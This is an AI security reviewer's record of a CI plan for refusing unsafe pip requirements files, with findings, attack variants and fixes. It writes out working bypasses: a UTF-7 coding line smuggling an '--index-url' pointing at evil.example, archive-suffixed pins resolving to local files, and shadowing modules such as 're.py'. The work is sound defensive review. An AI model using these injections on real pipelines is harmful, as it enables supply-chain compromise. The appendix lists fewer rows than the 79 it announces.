# Security pass: CAPABILITY-SPEC-CS1B-PLAN revision 1.3.0 (Review Manifest seq 5)

**Verdict: REQUEST CHANGES.** SR-1 is closed. The boundary part of SR-2 is closed. The rule still does not match what pip reads: a PEP 263 coding line in the first two lines makes pip 25.2 decode the file with another codec, and the rule accepts the file. Pip then applies `--index-url` from it. This is a new High bypass in the text of revision 1.3.0. Two Medium bypass-class gaps (an archive-suffixed pin, and an interpreter that can load a shadowing module) and the open items SR-3 to SR-12 also need the planner's answer. Nothing here is approved, merged or recorded as a ledger row.

## Record identity

| Field | Value |
| --- | --- |
| Role | Security Reviewer (`AGENTS.md`, Agent Roles; Standard Section 7; Review Manifest seq 5) |
| Model | `claude-haiku-5-5` (Haiku 5.5) |
| Session | Not confirmed from inside this session. The side-session notes folder and the reply address in this session's brief name `local_8bcd367b-7825-45fa-bf99-85417687c360`. This record does not verify that id |
| Date | 2026-10-22 |
| Frozen head | `442676881ec5f6e9c638ca42d7677f052b871e95` (short `44267688`; `git rev-parse HEAD`, VERIFIED) |
| Plan blob | `59d07bf5d62ae275d71c54dda8797d4b6a4e2d93` (`docs/plans/capability-spec-cs1b-plan.md`; `git ls-tree HEAD`, VERIFIED) |
| Registry blob | `1cf40d4f2893033bf78e91842bc85b49b6c74846` (`docs/plans/capability-spec-cs1b-plan-id-registry.yaml`; VERIFIED) |
| Branch | `cs1b-sec-pass-rev130`, created at the frozen head. Not on origin before this push (`git ls-remote`, VERIFIED) |
| Repository changes | This file only. No plan, ledger, `.github/`, script or test change |

**Independence.** I was started as a separate session for this pass. I did not plan, edit or review revisions 1.0.0 to 1.3.0, the Tier 2 records, or the seq 3 security record. The plan's Document Control says the revision 1.3.0 planner was a planner session that also wrote the seq 3 record. Git does not identify sessions (the two commits I checked, `44267688` and `b37f6212`, both carry the author `t`), so I could not confirm that from git. I read the seq 3 record as a claim (see Section "Prior record" below). I am not the revision 1.3.0 planner and not the seq 3 author, on the plan's own account and on what I can observe.

Labels follow `AGENTS.md` Section 1. VERIFIED means observed in this pass by reading the file, running a command or running a scratch test. DOCUMENTED means taken from a vendor document or from pip's source, and read by me but not run against the CI runner. ASSUMED means not checked.

## Scope and method

- **Read, in full, at the frozen head:** `AGENTS.md` (Agent Roles, Sections 4, 12, 14, Section 1 labels); `docs/plan-and-phase-standard.md` Section 7 (adversarial review; the rest of the standard was not read in this pass); the whole plan (860 lines); `.github/workflows/ci.yml` (Fast validations, lines 27 to 257, and the downstream job `needs:` lines); `.github/scripts/classify-ci-changes.sh`; `.github/CODEOWNERS`; `scripts/requirements-lint.txt`; `scripts/requirements-plan-tests.txt`; `scripts/validate-plan-standard-v5.py`; `scripts/lint-plan-template.py` (the version-row and packet lines); the diff from revision 1.2.0 to 1.3.0 (`git diff 23a2af8a 44267688`); the ledger row O101 (`docs/evidence/gate-ledger.md`); the seq 3 record at `b37f6212`, read last.
- **pip source read directly** (pip 25.2.0, `pip/_internal/req/req_file.py` lines 41 to 47, 86 to 97, 173 to 181, 495 to 561, 594 to 620; `pip/_internal/req/constructors.py` lines 256 to 297; `pip/_internal/utils/filetypes.py`).
- **Interpreter:** local Python 3.11.9 on Windows, pip 25.2.0, run with `python -I`. CI uses Python 3.12 on Ubuntu in the `Fast validations` job (`ci.yml` line 63); the CI pip is not pinned by the plan. Behaviour on CI is ASSUMED to match (see Open items O-1).
- **Corpus:** 79 requirement-file variants (both real files, and 77 adversarial variants written by me). An independent implementation of the revision 1.3.0 text (D.CSB.1(a1) to (a3), read literally, with the comment removal and surrounding-whitespace step read both ways; both readings gave the same verdict on every variant) was compared with the lines `pip._internal.req.req_file.get_file_content` and `preprocess` return under `-I`. Scratch files and scripts were kept outside the repository and are not committed.
- **Shadow tests:** a scratch virtual environment with pytest 8.3.4 and PyYAML 6.0.2 (the two pins of the plan's catalog test). Scratch repositories with a root `yaml.py`, a `tests/yaml.py`, a `pytest.ini`, and a `tests/conftest.py`.
- **End-to-end:** `python -I -m pip install --dry-run` on three requirement files, with the index named in the file, pointing at `127.0.0.1` on a port with no server. This shows which index pip contacts. Nothing was installed.
- **Repository-level checks:** the validator baseline (`python -I scripts/validate-plan-standard-v5.py`); `git ls-tree`, `git rev-parse` and `git cat-file` on `origin/main`; the CODEOWNERS line numbers the plan cites; the diff from revision 1.2.0 to 1.3.0.

## Results by item

| Item | Verdict | Where |
| --- | --- | --- |
| (1) D.CSB.1(a) rule text: a1, a2, a3 | REQUEST CHANGES | F-1, F-2, F-3 |
| (2a) Closes SR-1 (backslash in a comment hides an option) | PASS | P-1 |
| (2b) Closes SR-2 (line boundaries other than LF) | PASS for the nine boundary characters and NUL, DEL, BOM and UTF-16; REQUEST CHANGES for the decoding step that the rule's byte view assumes | P-2, F-1 |
| (3) D.CSB.1(b): `-I` test step and the C10 yaml-origin assertion | PASS for a root-level `yaml.py`; REQUEST CHANGES for the files the hold leaves out and for the wording | P-4, F-4, F-5 |
| (4) D.CSB.2: standard 6.0.0 activation as the text states it | REQUEST CHANGES (M1, M2, M0 and the archive pin) | F-7, F-8, F-9, F-10 |
| (5) OD-3 / O101 item (3) owner-merge hold scope | REQUEST CHANGES (scope and sequencing) | F-4, F-13 |
| (6) Closure-record residual | REQUEST CHANGES until the owner records a decision | F-6 |
| Review Manifest rows 3, 4, 5 | REQUEST CHANGES (row 3 independence statement) | M-1 to M-4 |

## Attacks and results

Each attack was run against the rule as written (corpus, independent implementation) and, where the rule accepts, against pip 25.2's own reading. The full table of 79 results is in the Appendix.

| ID | Control | Attack | Result |
| --- | --- | --- | --- |
| X-1 | a2 | Trailing comment ending in a backslash, then an option line (`pkg==1.0 # c \`) | Refused. Pip joins the two lines and the comment hides the option, so pip applies no option. The mechanism of SR-1 is confirmed |
| X-2 | a2 | Comment line ending in a backslash, then an option; leading-space variant; backslash-only comment at end of file with and without LF | Refused |
| X-3 | a2 | Backslash inside a pinned name (`pk\g==1.0`) | Refused |
| X-4 | a1 | Each of nine boundary characters (CR, VT, FF, FS, GS, RS, NEL, U+2028, U+2029) between a comment and an option, and between a pin and an option (18 variants) | Refused at a1. Pip applies the option in each case. SR-2 boundaries are closed |
| X-5 | a1 | U+001F (not a pip boundary) inside a comment | Refused at a1 (it is outside 0x20 to 0x7E) |
| X-6 | a1 | NUL and DEL in a pin and in a comment; non-ASCII in a comment | Refused at a1 |
| X-7 | a1 | UTF-8 BOM before a pin and before an option; UTF-16 with BOM for a pin and for an option | Refused at a1. Pip reads the decoded text correctly in each case, so the refusal is fail-closed |
| X-8 | a1 | Non-breaking space and tab before an option | Refused (a1 for the NBSP; a3 for the tab, since the stripped line begins with `-`) |
| X-9 | a3 | Tab between pin and comment (`pkg==1.0\t# c`); spaces before a comment; whitespace-only lines; empty file; comment-only file | Accepted. Pip reads one pin, or nothing. No effect |
| X-10 | a3 | Tab inside a pin (`pkg\t==1.0`) | Refused |
| X-11 | a3 | Option, `-r`, `-c`, `-e`, direct reference `@`, `://`, marker `;`, extras, `===`, `~=`, `!=`, range `,<2`, hash option, `${VAR}` in name and version, `--index-url` at line start | Refused |
| X-12 | a3 | Name with upper case, dots, underscores, leading digit; version with local label or epoch | Accepted. Pip reads the same text. Not a control target |
| X-13 | a3 | Pin with no final LF; option with no final LF | Pin accepted, no effect. Option refused |
| X-14 | a3 | Version ending in an archive suffix: `foo==x.zip`, `foo==1.0.tar.gz`, `foo==1.0.whl` | Accepted by the rule. With a file of that name present in the working directory, pip resolves the line to that local file (`link` set to a `file:` URL, requirement `None`). See F-2. `.whl` fails closed in pip when no such file exists |
| X-15 | a1 + pip | PEP 263 coding line `# -*- coding: utf-7 -*-` on line 1, followed by `# x +AAo---index-url https://...` | **Accepted by the rule.** Pip decodes the file as UTF-7 and applies `--index-url`. See F-1 and X-17 |
| X-16 | a1 + pip | Same payload with `# coding: utf-7` on line 2 | **Accepted by the rule.** Pip applies the option. See F-1 |
| X-17 | a1 + pip | End-to-end: the X-15 file with `pkg==1.0`, dry run under `-I` | Pip reports `Looking in indexes: http://127.0.0.1:8765/simple/`, so the injected index is in use. The same option written in plain text (refused by the rule) gives the same index line. A file with no option uses the default index |
| X-18 | a1 + pip | Coding line on line 3 (pip ignores it); coding line with a leading space; `CODING:` in upper case | Accepted. Pip ignores each declaration and reads no option. Controls |
| X-19 | a1 + pip | `coding: cp037` and `coding: utf-16` (declared codecs) | Accepted in both cases. Pip decodes the same ASCII bytes to other characters in each case (decoding divergence). The probes found no option: cp037 maps ASCII bytes to no ASCII letters, and the utf-16 file decodes to other text. The divergence is what F-1 is about |
| X-20 | a1 + pip | `coding: latin-1` with a plain pin | Accepted, same reading. Control |
| X-21 | Interpreter | A file `re.py` in the working directory, and a non-`-I` Python reading a script from stdin (the way a refusal step written inline would run) | The root `re.py` is imported and its code runs; the stdlib `re` is shadowed. With `-I` the stdlib module loads. See F-3 |
| X-22 | D.CSB.1(b) | Root-level `yaml.py`, `python -I -m pytest tests/test_c10.py` | Passes. C10 sees PyYAML from site-packages. Protected |
| X-23 | D.CSB.1(b) | Same, without `-I` | C10 fails. Detected |
| X-24 | D.CSB.1(b) | `tests/yaml.py`, with `-I` | Imported at collection (its import-time code runs before the assertion), then C10 fails. Detected, not prevented. See F-5 |
| X-25 | D.CSB.1(b) | `pytest.ini` with `pythonpath = .` and a root `yaml.py`, with `-I` | The root module is loaded, and C10 fails. The `-I` protection is undone by a file the hold does not cover. See F-4 |
| X-26 | D.CSB.1(b) | `tests/conftest.py` (auto-loaded by pytest), with `-I` | Loaded and executed. Not in the hold. See F-4 |
| X-27 | Hold | Closure forged in `docs/verification/units.yaml` plus a `docs/evidence/unit-*/closure*.md` file | Not in the hold. Accepted residual in Section 15 (SR-6, see F-6) |
| X-28 | Packet (M0-M2) | Changed packet whose `Standard version` value cites any token (`5.0.0 (O1)`) | Passes M2 as written, because only the citation text is read (F-7) |
| X-29 | Packet (M1) | Read literally, the version key is compared with spaces removed from the cell but not from the key | No cell matches, so the version row is never found (F-8) |
| X-30 | Packet (M0) | Version key renamed and one numbered heading dropped | Not a packet, so no check runs (F-9, SR-9) |
| X-31 | Install surface | Option line in `ansible/requirements-python.txt` (CI line 167), or the unpinned `yamllint` install (CI line 162) | Outside the refusal (F-11, SR-8) |

## Findings

Each finding states a reproducible failure scenario, as the standard requires. Verdicts: PASS (no change needed) or REQUEST CHANGES.

**F-1 (High). A PEP 263 coding line makes pip decode the file with another codec, so the byte rule does not describe what pip reads. Verdict: REQUEST CHANGES.**
- Plan text: D.CSB.1(a) says the bytes are checked and then "the lines of (a3) are the lines pip reads", because (a1) and (a2) "exclude every character that `str.splitlines()` or pip treats as a line boundary other than LF". That holds only if pip decodes the bytes as ASCII. It does not always: `_decode_req_file` (`req_file.py` lines 594 to 620) reads the first two LF-split lines, and if a line that begins with `#` matches `coding[:=]\s*([-\w.]+)` (line 96), it decodes the whole file with the named codec. The refusal never looks at that.
- Failure scenario (reproduced, X-15, X-16, X-17): `scripts/requirements-lint.txt` begins `# -*- coding: utf-7 -*-`, followed by `# x +AAo---index-url https://evil.example/simple` and `pyyaml==6.0.2`. Every byte is printable ASCII, there is no backslash, and every LF-split line is a comment or a pin, so the rule accepts. Pip decodes `+AAo-` as LF, so pip reads `--index-url https://evil.example/simple` as its own line and applies it. End to end, pip 25.2 under `-I` contacts the named index. The PR can then choose the index for everything the job installs from this file.
- Blast radius, honestly stated: the job's workflow token is `contents: read`, no job in the file references a secret (seq 3 record, VERIFIED there and not re-read here), and the PR already runs Python from its own head in this job. The High rating is for the control's failure against the purpose the plan gives it: SEC6-1 is rated High, and the plan says the refusal closes it.
- Other codecs give the same class of divergence: cp037 maps ASCII bytes to different characters (X-19), and a declared UTF-16 codec decodes odd-length ASCII to other text (X-19).
- Fix (planner): refuse the file if the text `coding` appears anywhere, case-insensitively. This is the simplest rule and does not depend on pip's line range. Add E2 variants: the UTF-7 payload on line 1, the same on line 2, the cp037 probe, and a declared UTF-16 file. Replace the justification sentence in D.CSB.1(a) with the sentence that the refusal reads the same bytes pip decodes, and state why. Do not cite the seq 3 attacks A1 to A8 as covering decoding.
- Note on the planner's claim: the commit message of `44267688` says the rule was run on "the 40-odd variants of the record (no bypass)". The variants it names do not include a coding declaration. That claim does not hold for the revision 1.3.0 text.

**F-2 (Medium). A pin whose version ends in an archive suffix resolves to a local file when that file exists. Verdict: REQUEST CHANGES.**
- Plan text: "a `name==version` requirement" is the only form pip reads. The rule's version class `[A-Za-z0-9._+!-]` accepts `x.zip` and `1.0.tar.gz`.
- Mechanism (pip source, `constructors.py` lines 275 to 297): if a name's text ends in an archive extension, `_get_url_from_path` returns a `file:` URL when a file with that exact text exists relative to the working directory. The CI working directory is the repository root (ASSUMED: default `GITHUB_WORKSPACE`).
- Failure scenario (reproduced, X-14): a PR adds a file named `foo==x.zip` at the repository root and adds the line `foo==x.zip` to `scripts/requirements-plan-tests.txt`. The refusal accepts. `install_req_from_line("foo==x.zip")` under `-I` returns a `file:` link and no requirement, so pip installs that local archive instead of a pin. The archive is PR-controlled content, so this does not cross a trust boundary the PR does not already cross in CI. It does defeat the rule's stated property that the file names only index pins.
- Fix (planner): refuse any line whose text, lower-cased, ends with one of the suffixes pip's `is_archive_file` tests (`.tar`, `.tar.bz2`, `.tar.gz`, `.tar.lz`, `.tar.lzma`, `.tar.xz`, `.tbz`, `.tgz`, `.tlz`, `.txz`, `.whl`, `.zip`; `pip/_internal/utils/filetypes.py`, 25.2). Pin the list in the test. Add E2 variants: `foo==x.zip` with and without the file present. Re-check the list against the CI pip when O-1 is closed.

**F-3 (Medium). The refusal step's interpreter is not stated, and a non-`-I` Python can load a shadowing module from the working directory. Verdict: REQUEST CHANGES.**
- Plan text: `-I` is required only for the new test step (b). The refusal step (a) is an "inline" step that "reads the bytes". Its interpreter, flags and working directory are not stated.
- Failure scenario (reproduced, X-21): a PR adds a root-level `re.py`. A Python started from stdin or with `-c` in the repository root (the working directory is first on `sys.path`) imports that file and runs its code, so the refusal can be made to pass or to print anything the PR chooses. With `python3 -I` the stdlib module loads. The refusal runs before `scripts/validate-plan-standard-v5.py` (CI line 227), so the validator's stdlib-shadow check (`check_no_stdlib_shadow`) does not run first.
- Fix (planner): state in D.CSB.1(a) that the refusal is shell-only (for example `LC_ALL=C`, with `grep` and a byte check) or runs `python3 -I`, and add a root-level `re.py` variant to E2.

**F-4 (Medium). The owner-merge hold does not cover the files that change how pytest runs the catalog test. Verdict: REQUEST CHANGES (open since seq 3, SR-4).**
- Plan text: the hold (O101 item (3), OD-3) names `docs/capabilities/` and `tests/test_capability_catalog.py`. Section 11 says `-I` and C10 keep a root-level module from shadowing PyYAML.
- Failure scenario (reproduced, X-25, X-26): an agent merges a PR that adds `tests/conftest.py` (or `pytest.ini` with `pythonpath = .`). Neither file is in the hold or in the classifier's `plan` patterns, so that PR does not run the catalog test at all. A later catalog PR, which the hold sends to the owner, then runs the test with the unreviewed file in place. `conftest.py` loads and executes under `-I` (verified). `pytest.ini` re-adds the working directory to `sys.path`, which undoes `-I`. C10 detects the shadow when it sees one, but a conftest can change what the test asserts, and nothing in the hold stops the agent-merged file from doing so.
- Fix (planner and owner): extend the hold, and the classifier's `plan` patterns, to every file that can change how pytest loads the test or the catalog: any `conftest.py`, `pytest.ini`, `pyproject.toml`, `setup.cfg`, `tox.ini`, `tests/__init__.py`, `*.pth`, `sitecustomize.py`, `usercustomize.py`. Add a test that names each one in the hold text. The owner decides whether the extended hold is OD-3 or a separate row.

**F-5 (Low). Section 11 says `-I` "keeps" a shadow out. That is true for the working directory and `PYTHONPATH`, not for `tests/`. Verdict: REQUEST CHANGES (wording).**
- pytest in prepend mode inserts the test file's directory (here `tests/`) on `sys.path`. `-I` does not stop that (X-24). C10 detects the shadow after the shadow module's import-time code has run. The new step therefore detects rather than prevents a `tests/` shadow.
- Fix: write "keeps a module in the repository root or the working directory from shadowing PyYAML; a module in `tests/` is detected by C10, after it is imported". No code change needed.
- The existing unprotected steps (CI line 221 `python3 -m pytest`, and lines 231 to 248) run without `-I` in the same job. A root `yaml.py` shadows PyYAML for them. This is the seq 3 finding SR-7, still open, and the plan's own deferred item (T2-27). It is outside this rule, and the owner decides it before D.CSB.2.

**F-6 (Medium). Closure-record residual: an agent can make dependents `READY` through ordinary files, and no control in the plan reads closure. Verdict: REQUEST CHANGES until the owner records a decision (SR-6, open).**
- Plan text: Section 15 accepts it and calls extending the hold "an owner item". Preflight rechecks the same closure file (Section 8.1), so the forged record also passes the build-time check.
- Verified: `docs/verification/units.yaml` carries 102 unit `state` fields (VERIFIED by grep in this pass). Closure records are ordinary files under `docs/evidence/unit-<M>/`. Neither path is in the O101 item (3) hold or in CODEOWNERS (CODEOWNERS covers `docs/verification/` but code-owner review is not required on `main`; the last VERIFIED reading is the seq 3 record's `gh api` read, not re-read here).
- Failure scenario: a PR sets one unit to `CLOSED` and adds `docs/evidence/unit-M/closure.md`. The catalog test passes (it does not check closure), the map shows dependents `READY`, and Preflight reads the same file.
- Fix (owner decision, before D.CSB.1 merges): either extend the hold to `docs/verification/units.yaml` and `docs/evidence/unit-*/closure*.md`, or record an acceptance row for this residual with its expiry.

**F-7 (Medium). D.CSB.2 M2 accepts any citation. Verdict: REQUEST CHANGES (SR-5, open; not changed by revision 1.3.0).**
- Plan text (Section 8.3, M2): a changed packet whose declared token is not the active version passes "if its `Standard version` value cites a recorded transition row by ID". "The check reads only that citation", and "the reviewer checks that the cited row exists".
- Failure scenario (X-28): a materially revised packet keeps `5.0.0 (O1)`. M2 passes. M3 does not apply, because the packet does not declare the active version, so no map is required. `O1` is not a row, and nothing reads it.
- Fix (planner and owner): either define the citation pattern and have the check verify that the row exists in `docs/evidence/gate-ledger.md` and names the packet, or make M3 apply to every changed packet except a named transition. This is the owner's P2-3 decision.

**F-8 (Low). Literal reading of M1 finds no version row. Verdict: REQUEST CHANGES (text).**
- Plan text (M1): "its first cell, with backticks and spaces removed, starts with `Standard version`". Read literally, the cell `Standard version` becomes `Standardversion`, which does not start with `Standard version` (X-29; checked: the comparison is False).
- Failure scenario: an implementer who follows the text exactly finds no version row in any packet. M2 and M3 then never run, and the map rule fails open.
- Fix: say that the key and the cell are normalised the same way (for example both with spaces and backticks removed, and the key written as `Standardversion`), and add a test that a packet with the row found by its key and no map fails `MAP_MISSING`.

**F-9 (Low). Packet detection can be evaded by renaming the key and dropping one heading. Verdict: REQUEST CHANGES (SR-9, open).**
- Plan M0: a file is a packet if it has a version row (found by key) or all sixteen headings; "a file that is neither is not a packet". Renaming the key and omitting one heading leaves neither (X-30).
- Fix: treat every added file under `docs/plans/` and `docs/*.md` with a Document Control table as a packet by path, and fail `NOT_A_PACKET` if it has neither; require exactly one version row (`VERSION_ROW_AMBIGUOUS` otherwise).

**F-10 (Low). The 4.0.0 archive loses its hash pin. Verdict: REQUEST CHANGES (SR-10, open).**
- The validator pins one archive, the 4.0.0 file (`scripts/validate-plan-standard-v5.py` lines 20 and 30). The plan says the pins "move to 6.0.0" and that the 5.0.0 archive is added to `ARCHIVED_STANDARDS` (`lint-plan-template.py` line 53). Nothing says the 4.0.0 hash survives. The plan's EG.CSB.2 checks the 5.0.0 archive by git blob `8169dcde...` (VERIFIED: `origin/main:docs/plan-and-phase-standard.md` is that blob), while the validator uses SHA-256 of the file bytes.
- Fix: pin each archived standard by SHA-256 in a path-to-hash map, record the 5.0.0 SHA-256 in `eg2-activation-review.md`, and keep the 4.0.0 pin.

**F-11 (Medium). SEC6-1 is described as addressed, but the refusal covers two files. Verdict: REQUEST CHANGES (SR-8, open).**
- CI line 162 installs `yamllint` unpinned, and CI line 167 installs `ansible/requirements-python.txt` with `-r`. Both run in the same job before the plan steps (VERIFIED). Neither is covered by the refusal. A PR that adds `--index-url` to the Ansible file is not refused (X-31).
- Blast radius, per the seq 3 record and not re-verified here: the workflow has `contents: read` and no job references a secret, so the path gives no secret or write access; the PR already runs Python from its own head in this job.
- Fix (owner): state in SEC6-1 and Section 15 that the refusal covers two files; record the Ansible and yamllint installs as a follow-up with an owner row, or extend the refusal to them.

**F-12 (Low). Open items from the seq 3 record that revision 1.3.0 does not change.** Verdict: REQUEST CHANGES, owner and planner decisions needed; each is listed under Open items.
- SR-3 (Medium): the rule checks form, not the package name. A PR can pin a different PyPI project. Owner: accept as a residual with an acceptance row, or require an expected-name list.
- SR-7 (Low): the existing unprotected Python steps (see F-5).
- SR-11 (Low): the strict loader's duplicate-key check (L1) may miss duplicate NaN keys. No test vector covers it. The plan's L1 text still says "compares the constructed key". Add V17 to V19.
- SR-12 (Low): attack E2 says "before any install" but does not say how the variants are run, and C10 "outside the repository root" has no comparison method. Fix: put the refusal logic in a file that the E2 tests call, compare with `Path.resolve()` and `is_relative_to()`, and assert `sys.flags.safe_path` in C10.

**F-13 (Low). The order of the hold and D.CSB.1 is not stated. Verdict: REQUEST CHANGES (text).**
- O101 item (3) ends when "CS-1b's CI step is merged and its own owner rows on governed catalog changes bind". The plan (Section 2, OD-3) says the hold continues after D.CSB.1 merges, but does not say that OD-3 binds before or with D.CSB.1. If D.CSB.1 merges first, the end condition of O101 item (3) is read as met for a day, and the hold has a gap.
- Fix: state that OD-3 binds no later than the D.CSB.1 merge.

**Passes**

- **P-1 (SR-1 closed). PASS.** Every backslash is refused at a2 (X-1 to X-3). Pip's own behaviour (the joined comment hides the option) is confirmed, so the refusal is needed and sufficient for this mechanism.
- **P-2 (SR-2 boundaries closed). PASS.** The nine boundary characters, NUL, DEL, BOM and UTF-16 are refused at a1 (X-4 to X-7). The pip view of each refused file contains the option it would hide. The closure depends on F-1 being fixed, because a1 assumes pip decodes as ASCII.
- **P-3 (real files). PASS.** Both real files are accepted by the rule and read by pip as seven pins (`scripts/requirements-lint.txt`) and one pin (`scripts/requirements-plan-tests.txt`), with no option (VERIFIED, corpus `real-lint`, `real-plan`).
- **P-4 (`-I` and C10 for a root module). PASS.** With `-I`, a root-level `yaml.py` is not loaded and C10 passes against site-packages; without `-I`, C10 fails (X-22, X-23). The C10 wording "outside the repository root" is adequate for that case.
- **P-5 (pin-plus-trailing-comment). PASS.** `pkg==1.0 # c` and `pkg==1.0\t# c` are accepted, and the comment regex consumes the whitespace before `#`, so the literal and the stripping readings agree (X-9). The plan's E2 requirement "a pinned line with a trailing comment must pass" holds.
- **P-6 (ordering). PASS.** The refusal is a step at the start of `Fast validations`, before "Install pinned lint dependencies" (CI line 83). The eight other jobs that install `scripts/requirements-lint.txt` (namespace-rules, monitoring-durability, rbac-guard-admission, object-safeguards-admission, declared-network-policies, auth-service-admission, temporal-workers-schema, temporal-worker-spread; CI lines 279, 359, 463, 488, 514, 539, 585, 608) each declare `needs: fast-validation` (VERIFIED), so they run only after the refusal passes. Their pip step also reads the same file bytes from the same checkout.
- **P-7 (classifier and path scope). PASS for the paths named.** The two requirements files are already in the `plan` class (`classify-ci-changes.sh`). The refusal step is unconditional (the plan puts the condition only on step (b)), and the install at CI line 83 is unconditional, so the refusal runs whenever the install does.
- **P-8 (validator baseline). PASS.** `python -I scripts/validate-plan-standard-v5.py` passes at the frozen head (VERIFIED). The activation pins match the current files.
- **P-9 (citations of CODEOWNERS and CI). PASS.** CODEOWNERS lines 7, 8, 9, 10 and 18 name the files the plan cites; CI line 225 carries the step label (VERIFIED).
- **P-10 (activation archive). PASS.** `origin/main:docs/plan-and-phase-standard.md` is blob `8169dcdade9ced443df1def69cd6fd0541961706` (VERIFIED), as the plan says. `docs/archive/plan-and-phase-standard-5.0.0.md` does not exist on `origin/main` yet (VERIFIED), as the plan says.

## Review Manifest rows 3, 4 and 5

- **M-1 (row 3 content). PASS.** Blob `e0aed3f82ab1519b811dff819d740648a8de94ec` at candidate `23a2af8af230773befa9375bdd2e9278a0b7df7a` matches `git ls-tree 23a2af8a` (VERIFIED). The counts (SR-1 and SR-2 High; SR-3 to SR-6 Medium; SR-7 to SR-12 Low) match the seq 3 record (VERIFIED). The record file exists at `b37f6212` (VERIFIED).
- **M-2 (row 3 independence). REQUEST CHANGES.** Row 3 says the seq 3 author was "separate from ... the planner of revision 1.3.0". Document Control of revision 1.3.0 says the revision 1.3.0 planner "also wrote that security record". The two statements cannot both be true as written. The row should say that the revision 1.3.0 planner and the seq 3 author are the same session type, and that seq 5 must not be that session. The seq 5 row (M-4) already says that.
- **M-3 (row 4). PASS as a placeholder.** Pending, Tier 2 pass 3, frozen revision 1.3.0 head, and independence wording that excludes passes 1 and 2 and the security passes. No content to check yet.
- **M-4 (row 5). PASS as a placeholder.** Pending, security pass 2, scope "closure of SR-1 and SR-2; status of SR-3 to SR-12", and independence "not the planner of revision 1.3.0; not the reviewer of Seq 3". This record covers that scope. Because the rule text changes under F-1 to F-3, this record's verdict is stale for any later head, and the planner's next revision needs a further pass (it would count as seq 6 under the cap of 11).
- **M-5 (commit provenance). Note.** Commit `44267688` says the revised rule had "no bypass" on the record's variants. That claim is not evidence for the revision 1.3.0 text (F-1, F-2). The planner should not carry it into the plan's Review Manifest.

## Prior record (read last, treated as a claim)

`docs/evidence/capability-spec-cs1b/plan-security-pass-2026-10-22.md` at `b37f6212` covers head `23a2af8a`. I checked its claims as follows.

- SR-1 and SR-2 (its A1 to A8): confirmed. Its pip join behaviour (A1), boundary behaviour (A3 to A8) and the CR case (A8) reproduce (X-1, X-4).
- SR-4: confirmed and extended. Its "DOCUMENTED, not run" statement about `conftest.py` and `pytest.ini` is now VERIFIED (X-25, X-26).
- SR-6: as stated. The plan's Section 15 still accepts the residual.
- SR-7, SR-8, SR-9, SR-10, SR-11, SR-12: the text they cite is unchanged at the frozen head (VERIFIED by diff from `23a2af8a` to `44267688`, which touches only D.CSB.1(a) and the text that restates it). Their status is open.
- SR-3: open; the plan says so.
- SR-5 (M2): confirmed; open (F-7).
- Its O-2 (no code-owner review on `main`) was read through `gh api` in the seq 3 pass. I did not re-read branch protection in this pass.
- Its claim that the revision 1.2.0 refusal blocks A9 to A21 is consistent with my results for the same classes (X-2, X-4, X-7, X-8, X-11).

## Open items for the owner

- **O-1.** Pip version on the CI runner. The corpus ran on pip 25.2.0, Python 3.11, Windows. The CI runs Python 3.12 on Ubuntu with an unpinned pip. Record the CI pip version in `eg1-catalog-test.md` and re-run the corpus there (ASSUMED the decoding and archive behaviour match).
- **O-2.** F-4 and F-6: extend the hold, or record an acceptance row for each residual. Both are needed before D.CSB.1 merges.
- **O-3.** F-13: state whether OD-3 binds before or with D.CSB.1.
- **O-4.** SR-3 (package names): accept as a residual with an acceptance row, or require an expected-name list.
- **O-5.** F-7 (SR-5): the M2 citation rule and whether M3 covers citing packets (P2-3).
- **O-6.** F-11 (SR-8): the Ansible and yamllint install paths, as a follow-up row or in scope.
- **O-7.** F-5 and SR-7: `-I` for the existing `python3` steps, before D.CSB.2 merges (T2-27).
- **O-8.** Branch protection on `main` was not re-read in this pass. The last VERIFIED reading is the seq 3 record's `gh api` read.

## Next step

The planner revises D.CSB.1(a) for F-1 (decode rule and the coding refusal), F-2 (archive suffixes) and F-3 (interpreter: shell or `python3 -I`), adds the variants of X-14, X-15, X-16, X-19, X-21 and X-25 to E2, and fixes the wording of F-5, F-8 and F-13. The revision 1.3.0 seq 3 and seq 5 rows are then updated. A further security pass by a session that is neither the revision 1.3.0 planner nor the seq 3 author is needed on the new head. The owner decides O-2 to O-8 in the same window.

## Limits

- No CI step was built or run. E1, E2, C10 and the classifier change are not built. The shadow tests above used pytest 8.3.4 and PyYAML 6.0.2 outside the repository.
- pip was run on Windows, Python 3.11. The archive-suffix and decoding behaviour of pip 25.2's source was read directly (DOCUMENTED by the source) and reproduced locally (VERIFIED on this platform only).
- The working-directory assumption for F-2 (CI cwd is the repository root) is ASSUMED, not checked on a runner.
- Standard Section 7 was read in this pass. The record follows its rules on identity, independence, packet hash and candidate SHA, its stale-verdict rule, and its "reproducible failure scenario" rule. The rest of the standard was not read here.
- Nothing in this record is an approval. No ledger row is written. The owner alone merges ledger rows and approves plans (`AGENTS.md` Section 16).

## Appendix: results of the 79 variants

The rule column is the literal rev 1.3.0 reading (both readings agree). The pip column is what pip 25.2 reads under `-I`. "BYPASS" means the rule accepts and pip reads a line that is not a pin. "decode divergence" means the rule accepts and pip reads different text, with no option in that sample.

| Variant | Rule | pip 25.2 (`-I`) |
| --- | --- | --- |
| archive_suffix_tar_gz_version | accepted | `foo==1.0.tar.gz` (local file if present, F-2) |
| archive_suffix_whl_version | accepted | `foo==1.0.whl` (F-2) |
| archive_suffix_zip_version | accepted | `foo==x.zip` (local file if present, F-2) |
| at_in_version | refused a3 | `pkg==1.0@https://x.example/` |
| backslash_in_pinned_name_control | refused a2 | `pk\g==1.0` |
| bare_url | refused a3 | `https://x.example/pkg.whl` |
| bom_utf8_option | refused a1 | `--index-url https://evil.example/simple` |
| bom_utf8_pin | refused a1 | `pkg==1.0` |
| coding_cp037_lf_probe | accepted | **decode divergence** (other characters; F-1) |
| coding_latin1_pin_control | accepted | `pkg==1.0` |
| coding_utf16_odd_length | accepted | **decode divergence** (garbage text; F-1) |
| coding_utf7_leading_space_control | accepted | (none) |
| coding_utf7_line1_option | accepted | **BYPASS**: `--index-url https://evil.example/simple` (F-1) |
| coding_utf7_line2_option | accepted | **BYPASS**: `--index-url https://evil.example/simple` (F-1) |
| coding_utf7_line3_control | accepted | (none) |
| coding_utf7_uppercase_key_control | accepted | (none) |
| comment_backslash_only | refused a2 | (none) |
| comment_only | accepted | (none) |
| comment_then_option_no_lf | refused a3 | `--index-url https://evil.example/simple` |
| compatible_release | refused a3 | `pkg~=1.0` |
| constraints_option | refused a3 | `-c other.txt` |
| del_in_comment | refused a1 | `pkg==1.0` |
| del_in_pin | refused a1 | `pkg==1.0\x7f` |
